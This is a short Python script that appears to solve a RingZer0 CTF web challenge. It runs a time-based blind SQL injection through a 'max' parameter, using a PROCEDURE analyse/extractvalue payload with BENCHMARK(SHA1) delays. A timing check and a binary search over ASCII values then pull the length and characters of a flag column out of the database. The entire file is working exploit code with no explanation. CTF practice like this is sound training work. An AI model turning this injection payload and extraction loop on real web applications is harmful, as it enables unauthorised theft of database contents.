#!/usr/bin/env python3
import time
from urllib.parse import quote

import requests

BASE = "http://challenges.ringzer0ctf.com:10189/clients.php?max="
BENCH = 12000000
PREFIX = "1,1 PROCEDURE analyse((select extractvalue(rand(),concat(0x3a,(IF("
SUFFIX = f",BENCHMARK({BENCH},SHA1(1)),1))))),1)"
EXPR = "SELECT `fl4g` FROM `flag` LIMIT 0,1"


def req(cond):
    url = BASE + quote(PREFIX + cond + SUFFIX, safe="")
    start = time.time()
    try:
        requests.get(url, timeout=35)
        return time.time() - start
    except Exception as exc:
        print("ERR", exc)
        return None


def check(cond):
    t1 = req(cond)
    if t1 is None:
        t1 = req(cond)
    if t1 is None:
        return False
    if t1 <= 3.0:
        print(f"F {cond} {t1:.2f}")
        return False
    t2 = req(cond)
    ok = t2 is not None and t2 > 3.0
    print(f"{'T' if ok else 'f?'} {cond} {t1:.2f} {t2}")
    return ok


def ascii_at(pos):
    lo, hi = 0, 126
    while lo < hi:
        mid = (lo + hi) // 2
        if check(f"ASCII(SUBSTR(({EXPR}),{pos},1))>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    return lo


def main():
    for cond in [
        f"LENGTH(({EXPR}))=9",
        f"LENGTH(({EXPR}))=10",
        f"LENGTH(({EXPR}))=11",
        f"LENGTH(({EXPR}))>9",
        f"LENGTH(({EXPR}))>10",
    ]:
        check(cond)
    for pos in range(8, 13):
        code = ascii_at(pos)
        print(f"POS {pos} ASCII {code} repr={chr(code)!r}")


if __name__ == "__main__":
    main()
